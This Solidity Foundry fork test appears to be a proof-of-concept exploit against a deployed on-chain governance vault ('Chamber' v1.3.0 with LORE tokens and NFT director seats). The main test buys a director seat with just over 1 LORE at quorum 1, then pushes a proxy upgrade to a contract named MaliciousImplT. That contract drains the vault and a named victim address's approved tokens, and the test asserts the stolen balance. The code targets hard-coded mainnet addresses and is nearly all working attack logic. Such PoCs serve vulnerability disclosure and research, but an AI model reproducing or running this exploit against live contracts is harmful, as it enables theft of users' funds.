// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";

interface IERC20T { function balanceOf(address) external view returns(uint256); function allowance(address,address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function transferFrom(address,address,uint256) external returns(bool); }
interface IERC721T { function ownerOf(uint256) external view returns(address); function totalSupply() external view returns(uint256); function tokenOfOwnerByIndex(address,uint256) external view returns(uint256); }
interface INFTT is IERC721T { function publicMint(uint8) external payable; }
interface IChamberT { function VERSION() external view returns(bytes32); function getQuorum() external view returns(uint256); function totalAssets() external view returns(uint256); function getSeatedAt(uint256) external view returns(uint256); function getTop(uint256) external view returns(uint256[] memory,uint256[] memory); function deposit(uint256,address) external returns(uint256); function delegate(uint256,uint256) external; function submitTransaction(uint256,address,uint256,bytes calldata,string calldata,uint256) external; function executeTransaction(uint256,uint256,bytes calldata) external; function getTransactionCount() external view returns(uint256); }
contract MaliciousImplT { function CHAMBER_ID() external pure returns(bytes32){return keccak256("loreum.chamber.implementation");} function drain(address t,address v,address to) external { uint256 b=IERC20T(t).balanceOf(v); if(b>0) require(IERC20T(t).transferFrom(v,to,b),"tf"); uint256 s=IERC20T(t).balanceOf(address(this)); if(s>0) require(IERC20T(t).transfer(to,s),"t"); } }
contract Ex406ForkTest is Test {
    address constant LORE=0x7756D245527F5f8925A537be509BF54feb2FdC99;
    address constant NFT=0xB99DEdbDe082B8Be86f06449f2fC7b9FED044E15;
    address constant CHAMBER=0xe716690d6Ee06e83944B6eECE5ED7888c9dC692E;
    address constant PROXY_ADMIN=0x0a1595AD586a8E9A5031f12a3232D0A1F927d349;
    address constant VICTIM=0xE6fB99a9977E92d0608a7DD74795a7EFfb455611;
    address constant SAFE=0x5d45A213B2B6259F0b3c116a8907B56AB5E22095;
    uint256 constant PIN=26741652;
    function setUp() public { vm.createSelectFork(vm.envOr("FORK_URL", string("https://eth.drpc.org")), PIN); }
    function onERC721Received(address,address,uint256,bytes calldata) external pure returns(bytes4){return this.onERC721Received.selector;}
    function test_exploit_minimum_capital() public {
        require(IChamberT(CHAMBER).VERSION()==bytes32("1.3.0"),"ver");
        require(IChamberT(CHAMBER).getQuorum()==1,"quorum");
        vm.deal(address(this),0.1 ether);
        uint256 before_=IERC721T(NFT).totalSupply();
        INFTT(NFT).publicMint{value:0.05 ether}(1);
        uint256 tokenId=before_+1;
        require(tokenId==71,"token");
        uint256 minCap=1e18+1;
        vm.prank(SAFE); IERC20T(LORE).transfer(address(this),minCap);
        IERC20T(LORE).approve(CHAMBER,type(uint256).max);
        uint256 shares=IChamberT(CHAMBER).deposit(minCap,address(this));
        require(shares==1e21+1000,"shares");
        IChamberT(CHAMBER).delegate(tokenId,shares);
        (uint256[] memory top,)=IChamberT(CHAMBER).getTop(1);
        require(top[0]==tokenId,"top");
        require(IChamberT(CHAMBER).getSeatedAt(tokenId)==block.number+1,"seatedAt");
        vm.roll(block.number+1); vm.warp(block.timestamp+12);
        MaliciousImplT m=new MaliciousImplT();
        bytes memory drainCall=abi.encodeWithSelector(MaliciousImplT.drain.selector,LORE,VICTIM,address(this));
        bytes memory upgradeCall=abi.encodeWithSignature("upgradeAndCall(address,address,bytes)",CHAMBER,address(m),drainCall);
        IChamberT(CHAMBER).submitTransaction(tokenId,PROXY_ADMIN,0,upgradeCall,"",0);
        uint256 nonce=IChamberT(CHAMBER).getTransactionCount()-1;
        IChamberT(CHAMBER).executeTransaction(tokenId,nonce,upgradeCall);
        require(IERC20T(LORE).balanceOf(CHAMBER)==0,"vault");
        require(IERC20T(LORE).balanceOf(VICTIM)==0,"victim");
        uint256 finalBal=IERC20T(LORE).balanceOf(address(this));
        require(finalBal==(2e18+1)+369998999999999999999995,"final");
    }
    function test_control_exact_1LORE_not_top() public {
        vm.deal(address(this),0.1 ether);
        uint256 before_=IERC721T(NFT).totalSupply();
        INFTT(NFT).publicMint{value:0.05 ether}(1);
        uint256 tokenId=before_+1;
        vm.prank(SAFE); IERC20T(LORE).transfer(address(this),1e18);
        IERC20T(LORE).approve(CHAMBER,type(uint256).max);
        uint256 shares=IChamberT(CHAMBER).deposit(1e18,address(this));
        require(shares==1e21,"equal shares");
        IChamberT(CHAMBER).delegate(tokenId,shares);
        (uint256[] memory top,)=IChamberT(CHAMBER).getTop(1);
        require(top[0]==2,"exact 1 LORE must not displace incumbent");
    }
    function test_control_nondirector_reverts() public {
        (bool ok,)=CHAMBER.call(abi.encodeWithSelector(IChamberT.submitTransaction.selector,999,PROXY_ADMIN,0,bytes(""),"",0));
        require(!ok,"non-director should revert");
    }
    receive() external payable {}
}
